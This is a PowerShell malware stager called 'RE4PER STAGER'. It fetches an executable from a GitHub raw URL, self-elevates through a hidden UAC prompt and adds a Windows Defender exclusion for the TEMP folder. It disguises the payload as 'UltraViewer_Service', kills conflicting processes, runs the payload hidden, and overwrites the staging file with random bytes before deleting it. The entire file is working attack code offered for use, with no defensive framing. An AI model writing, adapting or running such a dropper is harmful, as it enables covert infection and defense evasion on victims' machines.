# ============================================================
# RE4PER STAGER — download .tmp, stage to real name, execute
# real name in Task Manager, no logs, self-terminating
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service"          # NO " (32 bit)" suffix — that's a Task Manager UI artifact
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"
$RealPath     = Join-Path $TempDir "$RealName.exe"

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Invoke-Elevate {
    param([string]$ScriptPath)
    if (Test-Admin) { return $false }
    try {
        $cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ScriptPath`""
        Start-Process -FilePath "cmd.exe" -ArgumentList "/c start /min `"`" $cmd" -Verb RunAs -WindowStyle Hidden
        return $true
    } catch {
        return $false
    }
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try {
        $wc.DownloadFile($url, $dest)
        return $true
    } catch {
        return $false
    } finally {
        $wc.Dispose()
    }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        if ($br.ReadUInt16() -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        return ($br.ReadUInt32() -eq 0x00004550)
    } catch {
        return $false
    } finally {
        $fs.Close()
    }
}

function Stop-Conflicts {
    param([string]$Name)          # FIX: parameter name matches the call
    if ([string]::IsNullOrWhiteSpace($Name)) { return }   # FIX: guard null/empty
    # pass 1: kill by name unconditionally
    Get-Process -Name $Name -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
    # pass 2: verify, taskkill tree as last resort
    $survivors = Get-Process -Name $Name -ErrorAction SilentlyContinue
    foreach ($p in $survivors) {
        try { & taskkill.exe /F /T /PID $p.Id 2>$null | Out-Null } catch {}
    }
    Start-Sleep -Milliseconds 400
}

function Set-DefenderExclusion {
    param([string]$path)
    if (-not (Test-Admin)) { return }
    try { Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue } catch {}
}

function Start-Hidden {
    param([string]$path)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName         = $path
    $psi.UseShellExecute  = $false
    $psi.CreateNoWindow   = $true
    $psi.WindowStyle      = 'Hidden'
    $psi.WorkingDirectory = [System.IO.Path]::GetDirectoryName($path)
    try {
        [System.Diagnostics.Process]::Start($psi) | Out-Null
        return $true
    } catch {
        return $false
    }
}

function Remove-Stage {
    param([string]$path)
    try {
        if (Test-Path $path) {
            $len = (Get-Item $path).Length
            $fs = [System.IO.File]::Open($path, 'Open', 'Write')
            $junk = New-Object byte[] ([Math]::Min($len, 4096))
            (New-Object Random).NextBytes($junk)
            $fs.Write($junk, 0, $junk.Length)
            $fs.Close()
            Remove-Item $path -Force -ErrorAction SilentlyContinue
        }
    } catch {}
}

# ---- MAIN ----
# Handle both file-launch and irm|iex launch
$self = $MyInvocation.MyCommand.Path
if (-not $self) { $self = $PSCommandPath }
if (-not (Test-Admin)) {
    if ($self -and $self.Trim()) {
        if (Invoke-Elevate -ScriptPath $self) { [System.Environment]::Exit(0) }
    } else {
        # irm|iex path: no script file, re-fetch and elevate via -Command
        $url = $PayloadUrl -replace 'payload\.tmp.*', 'chud.ps1'
        $cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"irm $url | iex`""
        try {
            Start-Process -FilePath "cmd.exe" -ArgumentList "/c start /min `"`" $cmd" -Verb RunAs -WindowStyle Hidden
        } catch {}
        [System.Environment]::Exit(0)
    }
}

# 1. Download to .tmp
if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) {
    Remove-Stage -path $StagePath
    [System.Environment]::Exit(1)
}

Set-DefenderExclusion -path $TempDir

# 2. Copy .tmp to real-name .exe (this is what makes Task Manager show the real name)
try {
    Copy-Item -Path $StagePath -Destination $RealPath -Force
} catch {
    Remove-Stage -path $StagePath
    [System.Environment]::Exit(1)
}

# 3. Kill conflicts by bare name
Stop-Conflicts -Name $RealName

# 4. Execute hidden under real name
if (-not (Start-Hidden -path $RealPath)) { [System.Environment]::Exit(1) }

# 5. Wipe the .tmp transit file
Remove-Stage -path $StagePath

[System.Environment]::Exit(0)
